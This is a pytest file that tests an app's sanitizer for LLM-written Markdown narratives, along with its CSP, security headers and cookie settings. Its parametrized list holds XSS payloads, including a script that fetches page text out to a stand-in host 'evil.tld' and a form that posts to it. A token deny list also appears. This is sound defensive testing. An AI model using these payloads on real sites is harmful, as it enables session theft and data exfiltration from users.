"""Narrative sanitization and the response security headers.

The analyst's narrative is Markdown written by an LLM that has read the user's
uploaded spreadsheet, and the browser assigns the rendered HTML to .innerHTML.
So a cell in a file received from a supplier is an injection vector, and these
tests are what keep the sanitizer in the path.
"""
import re

import pytest

from src.web.app import render_narrative


# --------------------------------------------------------------------------
# Sanitization
# --------------------------------------------------------------------------

@pytest.mark.parametrize("payload", [
    "<img src=x onerror=alert('XSS')> Revenue rose.",
    "<script>fetch('https://evil.tld/'+document.body.innerText)</script>",
    "<svg onload=alert(1)></svg>",
    "<iframe src='//evil.tld'></iframe>",
    "<p onclick=alert(1)>text</p>",
    "<body onload=alert(1)>",
    '<img src="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">',
    "<object data='evil.swf'></object>",
    "<a href='javascript:alert(1)'>click</a>",
    "[click](javascript:alert(1))",
    "<form action='//evil.tld'><input name=card></form>",
    "<style>body{display:none}</style>",
    "<meta http-equiv=refresh content='0;url=//evil.tld'>",
])
def test_render_narrative_strips_dangerous_markup(payload):
    html = render_narrative(payload).lower()
    for token in ("<script", "onerror", "onload", "onclick", "javascript:",
                  "<iframe", "<svg", "<object", "<form", "<style", "<meta", "<img"):
        assert token not in html, f"{token!r} survived in {html!r}"


def test_render_narrative_keeps_legitimate_formatting():
    """Sanitizing must not gut the analyst's actual output."""
    html = render_narrative(
        "**Revenue** rose 12%.\n\n"
        "- North: $100\n- South: $200\n\n"
        "| region | total |\n|---|---|\n| North | 100 |\n\n"
        "See [the docs](https://example.com).\n\n"
        "`inline code` and a heading:\n\n## Summary\n"
    )
    for fragment in ("<strong>", "<ul>", "<li>", "<table>", "<td>",
                     "<code>", "<h2>", 'href="https://example.com"'):
        assert fragment in html, f"{fragment!r} was lost: {html!r}"


def test_render_narrative_handles_empty_input():
    assert render_narrative("") == ""
    assert render_narrative(None) == ""


def test_render_narrative_keeps_text_around_stripped_markup():
    """Stripping a tag must not discard the sentence it was hiding in."""
    html = render_narrative("<img src=x onerror=alert(1)> Revenue rose 12%.")
    assert "Revenue rose 12%." in html


# --------------------------------------------------------------------------
# Security headers + CSP
# --------------------------------------------------------------------------

def _csp(response):
    return response.headers.get("Content-Security-Policy", "")


def _directive(csp, name):
    match = re.search(rf"(?:^|;)\s*{name}\s([^;]*)", csp)
    return match.group(1).strip() if match else ""


def test_baseline_security_headers(client):
    headers = client.get("/").headers
    assert headers["X-Content-Type-Options"] == "nosniff"
    assert headers["X-Frame-Options"] == "DENY"
    assert headers["Referrer-Policy"] == "same-origin"


def test_csp_is_present_and_locked_down(client):
    csp = _csp(client.get("/"))
    assert "nonce-" in _directive(csp, "script-src")
    # The nonce is worthless if 'unsafe-inline' is also allowed: browsers ignore
    # the nonce, and injected onerror=/onclick= handlers run again.
    assert "'unsafe-inline'" not in _directive(csp, "script-src")
    assert _directive(csp, "frame-ancestors") == "'none'"
    assert _directive(csp, "object-src") == "'none'"
    assert _directive(csp, "base-uri") == "'none'"
    assert _directive(csp, "default-src") == "'self'"


def test_csp_nonce_is_fresh_per_request(client):
    first = _directive(_csp(client.get("/")), "script-src")
    second = _directive(_csp(client.get("/")), "script-src")
    assert first != second


def test_served_page_scripts_carry_the_csp_nonce(client):
    """A nonce in the header that is not on the tags would break the page."""
    response = client.get("/")
    html = response.get_data(as_text=True)
    nonce = re.search(r"'nonce-([\w-]+)'", _csp(response)).group(1)

    tag_nonces = re.findall(r'<script nonce="([\w-]+)"', html)
    assert tag_nonces, "no inline <script> carried a nonce"
    assert all(value == nonce for value in tag_nonces)

    # Any inline script WITHOUT a nonce would be blocked by the browser.
    unnonced = re.findall(r"<script(?![^>]*(?:nonce=|src=))[^>]*>", html)
    assert not unnonced, f"un-nonced inline script(s): {unnonced}"


def test_no_inline_event_handlers_in_the_page(client):
    """script-src omits 'unsafe-inline', so an onclick= attribute is dead markup.

    Regression: a health-chip onclick survived the CSP change and silently stopped
    working. Two things that hid it, both handled here -- the attribute can sit on
    its own line (so the scan spans the whole tag), and the chip only renders once
    a dataset is loaded (so the loaded state must be scanned too).
    """
    import io

    def handlers_in(html):
        return re.findall(r"<[a-zA-Z][^>]*?\son[a-z]+\s*=", html, re.DOTALL)

    empty = client.get("/").get_data(as_text=True)
    assert not handlers_in(empty), f"inline handler(s) on the empty page: {handlers_in(empty)}"

    client.post(
        "/upload",
        data={"file": (io.BytesIO(b"region,revenue\nNorth,100\nSouth,200\n"), "sales.csv")},
        content_type="multipart/form-data",
    )
    loaded = client.get("/").get_data(as_text=True)
    assert "health-chip" in loaded, "the dataset view did not render; scan is vacuous"
    assert not handlers_in(loaded), f"inline handler(s) once loaded: {handlers_in(loaded)}"


def test_hsts_only_when_cookies_are_secure(make_app, auth_env, login):
    plain = make_app(**auth_env).test_client()
    login(plain)
    assert "Strict-Transport-Security" not in plain.get("/").headers

    secure_app = make_app(**auth_env, COOKIE_SECURE="1")
    secure = secure_app.test_client()
    login(secure)
    assert "Strict-Transport-Security" in secure.get("/").headers


def test_session_cookie_is_hardened(make_app, auth_env):
    app = make_app(**auth_env)
    assert app.config["SESSION_COOKIE_HTTPONLY"] is True
    assert app.config["SESSION_COOKIE_SAMESITE"] == "Lax"
    assert app.config["SESSION_COOKIE_SECURE"] is False

    secure = make_app(**auth_env, COOKIE_SECURE="1")
    assert secure.config["SESSION_COOKIE_SECURE"] is True
